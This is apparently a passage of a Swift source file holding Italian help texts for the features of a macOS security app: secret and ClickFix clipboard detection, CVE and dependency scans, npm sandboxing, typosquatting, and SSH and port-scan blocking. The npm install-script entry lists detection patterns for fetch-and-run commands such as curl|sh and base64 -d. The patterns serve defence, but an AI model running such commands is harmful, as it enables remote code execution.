                recommendation: "Usalo per rivedere cosa è successo dopo un'interruzione automatica, o per confrontare le tendenze di rilevamento per categoria e periodo."
            ),
            LocalizedEntry(
                id: "feat_notification_history",
                title: "Cronologia notifiche (ultima settimana)",
                summary: "Conserva ogni notifica inviata da RoamSwitch per 7 giorni, così puoi rivedere gli avvisi che hai perso. Anche gli eventi registrati nella cronologia senza banner, come il rilevamento di una firma di test EICAR, appaiono qui. Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Audit sicurezza Mac» → «🔔 Cronologia notifiche…».
                • Conservazione: 7 giorni; le voci più vecchie vengono rimosse automaticamente ogni volta che ne viene registrata una nuova.
                • Contenuto: ora, titolo e corpo, inclusi gli avvisi di minaccia, gli eventi di connessione della Protezione link, i rilevamenti di ClickFix e chiavi segrete, e le interruzioni automatiche.
                • Firma di test EICAR: il file di test innocuo standard del settore non è una minaccia reale, quindi non viene messo in quarantena né bloccato e non appare alcun banner; viene solo registrato qui. Questo vale allo stesso modo per la protezione dei download, le scansioni rapide e le scansioni pianificate.
                • Lingua: titoli e testi sono mostrati nella lingua impostata ora nell'app, non in quella attiva al momento della registrazione. Vengono registrati anche i cambi del livello di protezione e gli avvisi di riavvio automatico del watchdog. Le notifiche registrate prima di questo supporto restano nella lingua in cui sono state registrate.
                • Un assistente IA può leggerla tramite lo strumento MCP `get_notification_history`.
                • Avvisi dello stesso tipo: gli avvisi dello stesso tipo che differiscono solo nei valori (un numero di porta, un indirizzo) mostrano banner e suono al massimo una volta ogni 10 minuti. Quelli trattenuti vengono comunque registrati qui ogni volta. I rilevamenti protetti (feat_automation_safety) e gli avvisi sullo stato di isolamento non vengono mai trattenuti da questo meccanismo.
                """,
                recommendation: "Se hai perso una notifica mentre eri fuori o occupato, controllala qui."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_auditor",
                title: "Protezione degli appunti (avviso di incollaggio chiave API e rimozione dei comandi ClickFix)",
                summary: "Sorveglia gli appunti solo sul dispositivo, avvisa quando è stata copiata una chiave API o una chiave privata così da non incollarla per errore, e svuota automaticamente gli appunti quando copi un comando dannoso che un sito truffaldino vuole farti eseguire (ClickFix). Attiva per impostazione predefinita nell'edizione gratuita.",
                details: """
                • Monitoraggio: controlla le modifiche agli appunti circa una volta al secondo. I contenuti non vengono mai inviati né memorizzati.
                • Chiavi rilevate: chiavi API e token di OpenAI, Anthropic, GitHub, AWS, Hugging Face, Google AI / Gemini, Slack e Stripe, oltre alle chiavi private RSA / SSH. Anche frasi seed di wallet crypto (BIP39) e chiavi private Bitcoin (WIF/BIP32), entrambe verificate tramite checksum per ridurre i falsi positivi.
                • Per le chiavi segrete: solo notifica («Chiave riservata rilevata negli appunti»); gli appunti non vengono svuotati, poiché una chiave trapelata può comunque essere revocata e rinnovata in seguito.
                • Per i comandi ClickFix: notifica («Comando sospetto rilevato negli appunti») e gli appunti vengono svuotati immediatamente, impedendo l'incollaggio ovunque fosse diretto: Terminale, Editor script, Spotlight o altrove. Questo integra feat_clickfix_guard, che sorveglia la cronologia della shell.
                """,
                recommendation: "Dopo aver copiato una chiave API, presta attenzione a dove la incolli, specialmente nelle chat IA e nei moduli web. Se l'hai condivisa per errore, revocala e rinnovala subito."
            ),
            LocalizedEntry(
                id: "feat_secret_leak_audit_tool",
                title: "Verifica manuale delle fughe di segreti / chiavi API (incolla testo o analizza un'intera cartella)",
                summary: "Uno strumento di verifica su richiesta che controlla istantaneamente il testo incollato o analizza una cartella in modo ricorsivo, mostrando numeri di riga, valori mascherati e passaggi di revoca per ogni tipo di chiave. Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Protezione malware» → «🔑 Verifica manuale delle fughe di segreti/chiavi API…», oppure lo strumento MCP `audit_secrets` (con `text` o `path`).
                • Metodo: espressioni regolari più un punteggio di entropia di Shannon. I valori rilevati vengono mostrati mascherati.
                • Analisi cartella: `.git`, `node_modules`, `target`, `vendor`, `dist`, `build`, `__pycache__` e `venv` vengono saltati automaticamente, così come i file oltre 2 MB e i binari.
                • Avviso sui permessi: scegliere una cartella protetta come Scrivania o Download mostra prima un unico avviso che spiega perché è necessario l'accesso e che la scansione è Zero Telemetry, prima della richiesta di macOS.
                • `audit_secrets` ha, per un percorso di directory, l'argomento booleano facoltativo `include_build_output`. La scansione ricorsiva della cartella non legge dist e build, per non segnalare due volte il codice generato; i file che un sito web pubblica restavano quindi non controllati. Con `include_build_output` a true legge anche le cartelle dist, build, out, .next/static, .output/public, .svelte-kit/output, public e static del progetto (o la cartella stessa se non ce n'è nessuna) e cerca chiavi API, chiavi private e chiavi di cripto-asset incorporate, JWT e source map (file .map) che non devono stare in produzione, e aggiunge `buildOutput` al risultato. Un valore trovato viene mostrato solo con i primi 4 caratteri e la lunghezza. I limiti sono 5 MB per file, 200 MB in totale e 20.000 file. Un link simbolico viene seguito solo se resta dentro la cartella.
                • Viene eseguito su un thread in background senza bloccare l'interfaccia. Nulla viene inviato da nessuna parte.
                """,
                recommendation: "Usalo prima di pubblicare un repository o di incollare codice in una chat IA."
            ),
            LocalizedEntry(
                id: "feat_package_cve_scan",
                title: "Verifica CVE dei pacchetti (Homebrew + 7 ecosistemi tra cui npm / PyPI / crates.io, Zero Telemetry)",
                summary: "Confronta i pacchetti Homebrew installati e i file di blocco delle dipendenze nelle cartelle di progetto che scegli con mappe di CVE note conservate sul dispositivo. La scansione stessa non effettua alcuna richiesta di rete. Disponibile nell'edizione gratuita.",
                details: """
                • Apri: «Protezione malware» → «📦 Verifica CVE dei pacchetti (Homebrew)…». Per le dipendenze, aggiungi le cartelle di progetto nella scheda Dipendenze.
                • Homebrew: `brew list --versions` viene confrontato con una tabella formula-CPE generata da dati NVD reali. I risultati riportano un livello di fiducia: confirmed (tabella verificata) o gray (corrispondenza di parola chiave non verificata che potrebbe essere un falso positivo).
                • Dipendenze: analizza package-lock.json / requirements.txt / Pipfile.lock / poetry.lock / Cargo.lock / Gemfile.lock / composer.lock / go.sum / pom.xml e li confronta con mappe di CVE note per npm, PyPI, crates.io, RubyGems, Packagist, Go e Maven (da OSV.dev, CVSS 7,0 o superiore).
                • Distribuzione dei dati: le mappe di CVE vengono recuperate circa una volta a settimana da un manifesto firmato, solo in ricezione. Prima del recupero risultano non ancora scaricate e non rilevano nulla.
                • Strumenti MCP: `run_package_cve_scan` (Homebrew) e `run_package_cve_scan_languages` (dipendenze, argomento `watchedFolders`).
                • Quando non è stato controllato nulla: senza Homebrew, con un brew che fallisce o senza pacchetti, la finestra mostra un «non è stato controllato nulla» grigio al posto del «nulla trovato» verde (homebrewInventory di `run_package_cve_scan` è brew_missing o brew_failed). Se l’aggiornamento dei dati CVE fallisce, finestra e menu mostrano l’ultimo aggiornamento riuscito e il motivo dell’errore, anche in feedUpdates di `get_guard_status`.
                • Quando gli aggiornamenti si fermano: se l'aggiornatore non controlla da una settimana un insieme di dati in uso (due settimane per le due mappe CVE, che vengono scaricate una volta a settimana; un controllo fallito conta come controllo), il menu mostra una riga di avviso con il nome dei dati e il momento dell'ultimo controllo. In `get_guard_status` la protezione signedUpdates risulta off con il motivo state_stale e quei dati hanno stale: true in feedUpdates. Sono la mappa CVE dei pacchetti e le regole web, l'elenco dei link finché gli aggiornamenti automatici della protezione link sono attivi (Pro) e la mappa CVE della scansione attiva finché la scansione attiva è attiva. Riavviando RoamSwitch il controllo avviene subito. Dati mai controllati non contano come fermi; le finestre mostrano «Non ancora aggiornato».
                • Verifica automatica (Pro, attiva per impostazione predefinita): senza aprire la finestra né usare MCP, quando la scrittura di un lockfile di una cartella di progetto registrata si è calmata, subito dopo l'avvio e una volta al giorno, controlla se le dipendenze contengono una vulnerabilità di cui la CISA ha confermato lo sfruttamento (KEV) o il cui EPSS è 0,9 o più e che nessuna accettazione in corso copre, e ti avvisa (le mappe CVE e l'elenco KEV cambiano ogni giorno, quindi anche un lockfile invariato può diventare interessato). Non viene inviato nulla. Una notifica per controllo; ciò che è già stato segnalato non si ripete (si segnala di nuovo se viene corretto e poi ritorna). Un ecosistema senza mappa CVE è considerato non controllato e non dice nulla, e finché non è registrata alcuna cartella non fa nulla (motivo no_folders_registered). Disattivala con «Verifica automaticamente le vulnerabilità delle dipendenze (Pro)» nel menu; il suo stato è dependencyWatch in `get_guard_status`. L'edizione Linux ha la stessa funzione (la fa il demone, senza distinzione Pro).
                • Node.js stesso: viene controllato anche il Node.js che non appartiene né a Homebrew né a MacPorts (installer ufficiale, nvm, fnm, Volta, asdf, mise o n, un tarball in /opt e simili). La versione viene letta senza eseguire il binario, aggiunta all’elenco Homebrew come `node <versione>` e confrontata con le righe node della stessa mappa. Su un Mac senza Homebrew, ciò che è stato trovato conta comunque come controllato.
                • PHP stesso: viene controllato anche il PHP che non appartiene né a Homebrew né a MacPorts (MAMP, XAMPP, un tarball o una compilazione dai sorgenti in /usr/local o /opt, phpbrew, asdf, phpenv o mise). La versione viene letta senza eseguire il binario, aggiunta all’elenco Homebrew come `php <versione>` e confrontata con le righe php della stessa mappa.
                • Livello: ogni rilievo nel risultato MCP porta tier (kev = nell'elenco KEV della CISA, epss_high = EPSS pari o superiore a 0,9, info = tutto il resto). `format: "sarif"` restituisce SARIF 2.1.0.
                """,
                recommendation: "Esegui regolarmente la scansione Homebrew, registra i progetti attivi nella scheda Dipendenze, e aggiorna tempestivamente i pacchetti con CVE gravi."
            ),
            LocalizedEntry(
                id: "feat_lockfile_tamper_guard",
                title: "Monitoraggio manomissioni dei lockfile delle dipendenze (Lockfile FIM, Pro)",
                summary: "Monitora continuamente package-lock.json / yarn.lock / pnpm-lock.yaml / npm-shrinkwrap.json tramite una baseline SHA-256, rilevando manomissioni esterne tramite CI o supply chain. Solo Pro.",
                details: """
                • Come aprire: attiva/disattiva dalla voce della barra dei menu «🔔/✅ Monitora periodicamente le manomissioni dei lockfile delle dipendenze (Pro)».
                • File monitorati: le stesse cartelle di progetto registrate nella scheda «Dipendenze» di «Verifica CVE dei pacchetti» — nessun elenco di cartelle separato.
                • Rilevamento: diff della baseline SHA-256 tramite CryptoKit, con rilevamento quasi in tempo reale via FSEvents più una scansione di backup oraria.
                • Urgenza della notifica: se npm/yarn/pnpm è in esecuzione al momento del rilevamento, viene registrato nella cronologia notifiche con un avviso silenzioso; altrimenti è un avviso critico normale. Il rilevamento stesso non viene mai saltato in entrambi i casi.
                • Disattivato automaticamente in caso di perdita della licenza Pro.
                • Accettare le modifiche: il riferimento non avanza mai da solo. Per una modifica fatta da te (ad es. npm install), scegli «Aggiorna il riferimento dei lockfile allo stato attuale…» nella barra dei menu per rendere lo stato attuale il nuovo riferimento. Le modifiche già segnalate vengono salvate, quindi la stessa notifica non si ripete dopo il riavvio dell'app.
                • Senza alcuna cartella registrata, non si sorveglia nulla. La voce di menu mostra «Nessuna cartella da sorvegliare» e la protezione è off in `get_guard_status` (motivo no_folders_registered). Registra le cartelle dei progetti in «Verifica CVE dei pacchetti».
                """,
                recommendation: "Registra i progetti importanti nella scheda «Dipendenze» di «Verifica CVE dei pacchetti» e lascia questa funzione attiva (predefinita quando Pro è attivo)."
            ),
            LocalizedEntry(
                id: "feat_package_lifecycle_script_scan",
                title: "Elenco degli script di installazione (script del ciclo di vita package.json npm, Pro)",
                summary: "Elenca gli script preinstall/install/postinstall/prepare dichiarati dai file package.json sotto node_modules. Mostra il codice eseguito incondizionatamente durante npm install — non è un verdetto di minaccia. Solo Pro.",
                details: """
                • Come aprire: menu «Protezione malware» → «📦 Verifica CVE dei pacchetti (Homebrew)…» → scheda «Script di installazione (npm) (Pro)». Analizza le stesse cartelle di progetto della scheda «Dipendenze».
                • Ambito: un livello sotto node_modules (più un livello aggiuntivo per i pacchetti @scope/). Non scende mai nel node_modules proprio di un pacchetto.
                • Segnalazione solo a titolo informativo: i comandi che corrispondono a curl|sh, wget|sh, eval(, base64 -d o node -e ricevono un badge ⚠️ — un'euristica leggera, non un verdetto; anche molti script legittimi (build di moduli nativi, ecc.) corrispondono.
                • Nessuna connessione di rete e non viene mai eseguito nulla — un elenco puramente statico.
                • Differenza rispetto allo stato verificato: «Segna lo stato attuale come verificato» registra lo stato attuale dei pacchetti (i comandi degli script solo come hash, e se un pacchetto contiene codice compilato). Dall'elenco successivo vengono mostrati i pacchetti che da allora hanno ottenuto codice eseguito durante l'installazione: uno script aggiunto, uno script il cui comando è cambiato, codice compilato aggiunto (`binding.gyp`, `.node`, `.so`, `.dylib`, `.dll` o un eseguibile) e un nuovo pacchetto che porta uno di questi elementi. Gli script e i pacchetti scomparsi non vengono mostrati. Solo una persona può segnare lo stato come verificato; né l'elenco né lo strumento MCP lo fanno (il risultato MCP contiene `drift` e `baselineAcceptedAt`). La registrazione si trova in `~/Library/Application Support/RoamSwitch/package_install_baseline.json` (modalità 0600).
                • Strumento MCP: `run_package_lifecycle_script_scan` (argomento `watchedFolders`, solo Pro).
                • Controllo automatico (Pro, attivo per impostazione predefinita): senza usare la finestra o MCP, l'app controlla da sola le cartelle di progetto registrate quando package.json, un lockfile o node_modules/.package-lock.json cambia e torna tranquillo, poco dopo l'avvio e una volta al giorno. Cerca un aumento del codice eseguito all'installazione e nomi di dipendenze simili a pacchetti noti, e ti avvisa (nessuna rete, nulla viene eseguito). Una cartella senza stato confermato non viene confrontata; ricevi un solo avviso per verificarla e registrarla. Solo una persona può segnare uno stato come confermato; il controllo automatico non modifica mai quel registro. Una voce di menu lo disattiva.
                """,
                recommendation: "Per ogni script contrassegnato con ⚠️, verifica se il pacchetto ne ha davvero bisogno — presta particolare attenzione agli script postinstall di pacchetti poco noti."
            ),
            LocalizedEntry(
                id: "feat_npm_audit_signatures",
                title: "Verifica firme/provenienza npm (npm audit signatures, opt-in, Pro)",
                summary: "Contatta il registro npm per verificare le firme/provenienza dei pacchetti installati. L'unica funzione di RoamSwitch che comunica con npmjs.com — disattivata per impostazione predefinita, richiede attivazione esplicita e conferma a ogni esecuzione. Solo Pro.",
                details: """
                • Come attivarla: l'interruttore «Attiva la verifica delle firme npm» nella scheda «📦 Verifica CVE dei pacchetti» → «Verifica firme npm (opt-in) (Pro)». Questo sblocca solo il pulsante «Esegui audit» per ciascuna cartella di progetto — non invia nulla da solo. Ogni esecuzione viene confermata con «Contattare il registro npm?».
                • Cosa fa: esegue `npm audit signatures` con la cartella indicata come directory di lavoro, contattando il registro npm (registry.npmjs.org). È l'unica funzione di RoamSwitch che comunica con npmjs.com.
                • Output: viene mostrato l'output del comando npm così com'è (mai interpretato autonomamente). Un codice di uscita diverso da zero, o termini come «invalid»/«missing registry signature» nell'output, ricevono un leggero indicatore di attenzione.
                • Se il comando npm non viene trovato, appare un messaggio che invita a installare Node.js/npm.
                • Strumento MCP: `run_npm_audit_signatures` (argomento `directory`, doppio blocco Pro più interruttore opt-in). `directory` è accettato solo all'interno di una cartella di progetto registrata in RoamSwitch. npm viene eseguito con il registro fissato su registry.npmjs.org, ignorando la configurazione npm dell'utente/progetto, con un timeout di 90 secondi.
                """,
                recommendation: "Attivala solo per un audit delle dipendenze prima del deployment o durante l'indagine su un sospetto compromesso della supply chain — non deve restare sempre attiva."
            ),
            LocalizedEntry(
                id: "feat_npm_sandboxed_install",
                title: "Installazione npm/pnpm in sandbox (roamswitch-npm, Pro)",
                summary: "Un vero wrapper di intervento, non solo rilevamento, che confina esclusivamente l'esecuzione degli script preinstall/install/postinstall/prepare all'interno di una sandbox senza accesso alla rete (sandbox-exec), eseguendo realmente l'installazione per conto vostro. Solo Pro.",
                details: """
                • Come attivarlo: il pulsante «Installa» in «📦 Verifica CVE dei pacchetti» → «Installazione in sandbox (npm/pnpm) (Pro)» posiziona il wrapper da riga di comando `roamswitch-npm` in ~/Library/Application Support/RoamSwitch/bin/.
                • Flusso a due fasi: ① La fase di download esegue `npm install --ignore-scripts` / `pnpm install --ignore-scripts` normalmente, con accesso alla rete. ② La fase degli script esegue `npm rebuild` / `pnpm rebuild` (oltre a `run prepare` se la root ne dichiara uno) sotto un profilo sandbox-exec con `(deny network-outbound)`.
                • Meccanismo della sandbox: la versione Linux utilizza bwrap per limitare il file system; poiché macOS non dispone di una tecnologia equivalente, viene invece utilizzato un blocco di rete, verificato su hardware reale (`(allow default)` + `(deny network-outbound)`). Le letture/scritture di file e l'avvio di processi figli non sono limitati.
                • Alias della shell: è possibile aggiungere al file di configurazione della shell due righe di alias che instradano `npm`/`pnpm` attraverso il wrapper (facoltativo, solo aggiunta — il contenuto esistente non viene modificato).
                • Anteprima: prima dell'esecuzione è possibile elencare gli script del ciclo di vita della cartella di progetto (lo stesso scanner usato da «Elenco degli script di installazione»).
                • Se sandbox-exec non è disponibile o fallisce, non si ricade mai silenziosamente in un'esecuzione senza sandbox. yarn non è supportato. Non esiste uno strumento GTK/MCP: è uno strumento da riga di comando utilizzato da un terminale.
                """,
                recommendation: "Per i progetti che contengono pacchetti sconosciuti, o per i progetti ottenuti da fonti esterne, utilizzare `roamswitch-npm install` al posto di un normale npm/pnpm install."
            ),
            LocalizedEntry(
                id: "feat_typosquat_guard",
                title: "Rilevamento typosquatting (npm/pnpm package.json, Pro)",
                summary: "Confronta i nomi delle dipendenze in package.json con un elenco di pacchetti npm popolari tramite distanza di modifica (Levenshtein 1-2), segnalando un possibile typosquatting come expres→express o loadash→lodash. L'app stessa non stabilisce alcuna connessione di rete per questo controllo. Solo Pro.",
                details: """
                • Ambito: solo le dependencies/devDependencies/optionalDependencies proprie del progetto in package.json (peerDependencies è escluso). Anche node_modules (dipendenze transitive già installate) è deliberatamente escluso — un errore di battitura viene introdotto nel momento in cui una persona aggiunge una dipendenza a package.json.
                • Logica di confronto: un'implementazione DP standard della distanza di Levenshtein confronta ogni nome di dipendenza con un elenco di pacchetti npm popolari. I pacchetti con scope (`@scope/pkg`) vengono confrontati in base al nome base (`pkg`). I candidati la cui lunghezza differisce di più di 2 vengono scartati da un pre-filtro economico. La soglia è una distanza di modifica fino a 2 per nomi popolari di 8 o più caratteri, solo distanza 1 per nomi più brevi.
                • Confronto senza la terminazione js: un nome di dipendenza che termina con `js` o `.js` (nodemonjs, zustand.js) viene confrontato anche senza tale terminazione con ogni nome popolare privato della propria (la terminazione porta la distanza semplice oltre la soglia). Solo il nome controllato deve avere la terminazione: un vero `chart` o `core` non è considerato un'imitazione di `chart.js` o `core-js`. I nomi che terminano con `-js` o `_js` (postcss-js) sono esclusi da questo secondo confronto.
                • Come l'elenco resta aggiornato: l'elenco dei nomi di pacchetti popolari con cui viene confrontato è distribuito da `PackageCveMapUpdater` tramite lo stesso manifest (recuperato circa una volta a settimana), di sola ricezione e firmato Ed25519 delle mappe CVE (un seed incorporato in fase di build più una sostituzione a due livelli, preferendo quella con `mapVersion` più recente). L'elenco può essere aggiornato senza attendere una nuova release dell'app.
                • Informazione di riferimento, non un verdetto — una whitelist nota sopprime alcuni pacchetti legittimi simili (ad es. preact), ma non è esaustiva.
                • Come aprirlo: scheda «📦 Verifica CVE dei pacchetti» → «Rilevamento typosquatting (Pro)», rivolta alle stesse cartelle di progetto della scheda «Dipendenze». MCP: `run_typosquat_scan` (argomento `watchedFolders`, solo Pro).
                • Controllo automatico (Pro, attivo per impostazione predefinita): senza usare la finestra o MCP, l'app controlla da sola le cartelle di progetto registrate quando package.json, un lockfile o node_modules/.package-lock.json cambia e torna tranquillo, poco dopo l'avvio e una volta al giorno. Cerca un aumento del codice eseguito all'installazione e nomi di dipendenze simili a pacchetti noti, e ti avvisa (nessuna rete, nulla viene eseguito). Una cartella senza stato confermato non viene confrontata; ricevi un solo avviso per verificarla e registrarla. Solo una persona può segnare uno stato come confermato; il controllo automatico non modifica mai quel registro. Una voce di menu lo disattiva.
                """,
                recommendation: "Ricontrolla ogni dipendenza contrassegnata con ⚠️ per un effettivo errore di battitura — presta particolare attenzione ai nomi di pacchetti sconosciuti."
            ),
            LocalizedEntry(
                id: "feat_dependency_source_scan",
                title: "Controllo delle origini delle dipendenze (pip / npm, Pro)",
                summary: "Legge i file del progetto e cerca impostazioni che permettono la dependency confusion (un pacchetto pubblico prende il posto di uno privato con lo stesso nome): extra-index-url di pip e scope npm provenienti da un registro privato che nessun .npmrc fissa.",
                details: """
                • Cosa segnala: ① `pip_extra_index_url`: una riga `--extra-index-url` / `extra-index-url` in requirements*.txt, pip.conf, pyproject.toml o uv.toml. pip interroga quell'origine e PyPI e prende la versione più alta, quindi vince un pacchetto pubblico con lo stesso nome e una versione maggiore. ② `npm_scope_not_pinned`: un file di lock npm (package-lock.json, npm-shrinkwrap.json, yarn.lock v1, pnpm-lock.yaml) risolve pacchetti di uno @scope da un registro diverso da npmjs.org, e nessun .npmrc del progetto, delle cartelle superiori fino a quella registrata o della cartella home associa quello scope con `@scope:registry=`.
                • Cosa non fa: non chiede a nessun registro se un nome è libero, non invia richieste di rete e non esegue nulla. Un risultato è un avviso su un'impostazione, non la prova di un attacco; viene elencata anche un'origine privata se è l'unico posto in cui quei nomi esistono. Le credenziali in un URL vengono scartate; si mostra solo l'host.
                • Non coperto: pacchetti npm senza scope da un registro privato (nessuna chiave .npmrc può fissarli), file di lock yarn Berry (non registrano l'origine), origini Poetry, uv `[[tool.uv.index]]` e URL di indice che non sono http(s).
                • Come aprirlo: scheda «📦 Verifica CVE dei pacchetti» → «Origini delle dipendenze (Pro)», rivolta alle stesse cartelle di progetto della scheda «Dipendenze». MCP: `run_dependency_source_scan` (argomento `watchedFolders`, solo Pro).
                """,
                recommendation: "Con pip, è meglio un solo `--index-url` verso un indice privato che rispecchia PyPI invece di `--extra-index-url`. Con npm, aggiungi `@scope:registry=<il tuo registro>` al .npmrc del progetto per ogni scope privato."
            ),
            LocalizedEntry(
                id: "feat_port_scan_guard",
                title: "Rilevamento scansioni delle porte in entrata (blocco automatico, Pro)",
                summary: "Rileva un IP di origine che ha contattato molte porte diverse (15 o più) in poco tempo (5 minuti) — la firma classica di strumenti di ricognizione come nmap/masscan — e invia una notifica. Una sorgente di scansione rilevata viene bloccata automaticamente per 10 minuti per impostazione predefinita. Solo Pro.",
                details: """
                • Come funziona: l'helper privilegiato monitora i log di pf (packet filter) tramite `tcpdump -i pflog0` e segnala un IP di origine che raggiunge un numero sufficiente di porte di destinazione diverse in una breve finestra temporale. Il rilevamento si basa esclusivamente sui log; non modifica né ispeziona mai il contenuto del traffico stesso. Corrisponde a `port_scan_detect.rs` dell'edizione Linux (nftables `log` + `journalctl`).
                • Blocco automatico: una sorgente di scansione rilevata viene aggiunta a una regola pf e bloccata per 10 minuti per impostazione predefinita tramite `PFRulesetCoordinator`. Il blocco automatico può essere attivato/disattivato indipendentemente dalla funzione di rilevamento stessa.
                • Notifiche: viene inviata una notifica macOS a ogni rilevamento (e blocco), registrata anche nella cronologia unificata degli incidenti.
                • Come aprirlo: barra dei menu → «Monitoraggio porte e dispositivi» → «🔍 Rilevamento scansioni delle porte in entrata (Pro)». Sia l'attivazione sia la disattivazione passano da una finestra di conferma. Si attiva automaticamente all'attivazione di Pro (la scelta di disattivarla viene mantenuta). Finché l'helper privilegiato non è approvato non succede nulla; parte da sola dopo l'approvazione. Solo il blocco automatico può essere disattivato separatamente, con «Blocca automaticamente le sorgenti di scansioni delle porte in entrata (10 min)» nello stesso menu.
                """,
                recommendation: "Non esiste una whitelist per IP e un blocco si annulla automaticamente dopo 10 minuti. Se esegui regolarmente uno strumento di scansione legittimo in casa o al lavoro (inventario risorse, scansione vulnerabilità, ecc.), valuta di disattivare il blocco automatico (mantenendo solo rilevamento/notifica) durante l'esecuzione, per evitare blocchi ripetuti per falsi positivi."
            ),
            LocalizedEntry(
                id: "feat_ssh_guard",
                title: "Rilevamento e blocco della forza bruta SSH (Pro)",
                summary: "Legge il registro di sshd solo finché l'accesso remoto (SSH) è attivo, rileva le sorgenti che falliscono molte volte l'accesso in poco tempo e ti avvisa. Per impostazione predefinita blocca le nuove connessioni SSH di quella sorgente per un'ora (4 volte più a lungo a ogni recidiva, fino a 7 giorni). Solo Pro.",
                details: """
                • Come funziona: l'helper con privilegi legge le righe di sshd tramite `log stream` (il registro unificato). Su un Mac con l'accesso remoto disattivato non viene letto nulla (una volta al minuto controlla solo se il servizio è caricato). Poiché il nome utente in una riga è scelto dall'attaccante, l'helper non interpreta le righe da solo: lo fa un processo separato con privilegi ridotti. L'indirizzo di origine viene letto dalla fine della riga (la parte scritta da sshd stesso), quindi un indirizzo falso inserito in un nome utente non può far bloccare una terza parte. Le righe scritte da qualcosa che non è sshd (per esempio `logger -t sshd`) vengono ignorate.
                • Errori conteggiati: `Failed password`, `Invalid user`, disconnessione prima dell'autenticazione e `maximum authentication attempts exceeded`. Lo stesso tentativo compare su più righe e non viene contato due volte; `Failed publickey` non conta. Predefinito: 6 in 10 minuti. IPv6 viene contato per /64.
                • Blocco: una regola pf scarta solo le nuove connessioni (SYN) verso le porte SSH (22 e ogni Port di sshd_config). Le sessioni già stabilite non vengono interrotte. Gateway, DNS e l'indirizzo di questo stesso Mac non vengono mai bloccati. Il blocco è gestito separatamente dal blocco per scansione delle porte, dal kill switch VPN e dal blocco delle porte, così nessuno rompe l'altro. Non avvia mai un isolamento di rete (Air-Gap). I blocchi scaduti vengono rimossi da una pulizia ogni minuto, quindi un blocco può durare fino a un minuto in più.
                • Esclusioni: le sorgenti nel tuo elenco di esclusione (IP/CIDR), quelle con una connessione SSH aperta in questo momento e quelle che hanno effettuato l'accesso con chiave pubblica negli ultimi 30 giorni non vengono mai bloccate. Su un Mac su cui gira fail2ban, sshguard o DenyHosts, il blocco viene lasciato a loro e ricevi solo una notifica.
                • Notifiche: solo quando una sorgente viene bloccata e quando un accesso riesce da una sorgente che stava fallendo (critica; la sessione non viene interrotta), raggruppate per sorgente. Un singolo errore non genera mai una notifica. Gli accessi (Accepted) vengono registrati con sorgente, account, metodo di autenticazione e impronta della chiave (gli ultimi 200) e alimentano anche l'indizio nelle notifiche di manomissione dei file di sistema. ATT&CK: T1110.
                • Come aprirlo: barra dei menu → «Monitoraggio porte e dispositivi» → «🔑 Rilevamento e blocco della forza bruta SSH (Pro)». Limiti, elenco di esclusione ed elenco delle sorgenti bloccate (con rilascio) sono in «Impostazioni del blocco forza bruta SSH…». Si attiva automaticamente all'attivazione di Pro (la scelta di disattivarlo viene mantenuta). MCP: `get_ssh_guard_incidents` (sola lettura).
                • Limitare le sorgenti SSH (Pro, disattivato di default): in «Impostazioni del blocco forza bruta SSH…», «Limita le sorgenti SSH» accetta gli indirizzi IP o gli intervalli consentiti (IPv4 e IPv6, CIDR possibile, fino a 64 righe). Quando è attivo, pf rifiuta le nuove connessioni (SYN) verso le porte SSH da qualsiasi sorgente non presente nell'elenco. Le sessioni già aperte non vengono interrotte. Questo Mac e il loopback sono consentiti anche senza essere elencati. L'helper privilegiato rifiuta l'attivazione se l'elenco è vuoto o se un accesso aperto in questo momento non è nell'elenco (il controllo dell'app non viene preso per buono). Se la regola non viene caricata in pf, non viene mostrata come attiva. Le connessioni tramite VPN (come Tailscale) sono valutate in base all'indirizzo di origine: aggiungi l'intervallo necessario (100.64.0.0/10 per Tailscale). Lo stato torna dopo il riavvio dell'helper e del Mac, e una Port aggiunta a sshd_config viene recepita entro un minuto. Non viene aggiunta alcuna regola pass, quindi non attraversa un kill-switch VPN. È una regola separata dai blocchi per forza bruta e non si influenzano a vicenda. Se Pro termina, non viene rimossa automaticamente; puoi sempre rimuoverla tu con «Rimuovi il limite».
                """,
                recommendation: "Se il tuo indirizzo cambia quando viaggi, accedi prima una volta con chiave pubblica oppure aggiungi l'intervallo all'elenco di esclusione, per non essere bloccato per errore. Se sei bloccato, rilascia la sorgente dall'elenco nella finestra delle impostazioni. Abbandonare l'autenticazione con password e usare solo la chiave pubblica rende inutile la forza bruta."
            ),
            LocalizedEntry(
                id: "feat_sensor_pairing",
                title: "Abbinamento RoamSwitch Sensor (codice di associazione, Pro)",
                summary: "Gestisce l'associazione di fiducia reciproca con un prodotto separato, «RoamSwitch Sensor» (un hub di controllo attivo dedicato), sulla stessa LAN. Usa un flusso di associazione attiva tramite un codice emesso dal Sensor — nessun rilevamento automatico mDNS, poiché si presume che il Sensor operi con un IP fisso. Solo Pro.",
                details: """
                • Come funziona: genera e conserva in modo persistente la propria coppia di chiavi Ed25519 di questo dispositivo. Per associarsi, questo dispositivo si connette al listener TCP del Sensor (porta 50543) con un codice di associazione monouso emesso dall'operatore del Sensor (scade 10 minuti dopo l'emissione), insieme all'indirizzo/nome host di questo dispositivo. Se il codice è valido, il Sensor aggiunge la chiave pubblica di questo dispositivo al proprio elenco di fiducia.
                • Richiesta di un controllo: dopo l'associazione, «Richiedi controllo al Sensor» chiede al Sensor di eseguire un controllo attivo (verifica di raggiungibilità). Poiché il Sensor genera i risultati in modo asincrono, l'helper privilegiato sempre attivo di questo dispositivo interroga il risultato ogni 5 minuti, fino a 5 volte. I risultati ottenuti vengono salvati anche su questo dispositivo e mostrati in «Risultati controllo» nella schermata delle impostazioni.
                • Come aprirlo: barra dei menu → «Monitoraggio porte e dispositivi» → «🔍 Abbinamento RoamSwitch Sensor…». Mostra la chiave pubblica/indirizzo di questo dispositivo (con pulsante di copia), i Sensor associati (con pulsante Disassocia), un modulo per inserire il codice di associazione e l'elenco dei risultati di controllo.
                • Usa lo stesso protocollo di controllo TCP dell'edizione Linux (`roamswitch-core::sensor_pairing`) — porta 50543, JSON delimitato da a-capo, firme Ed25519.
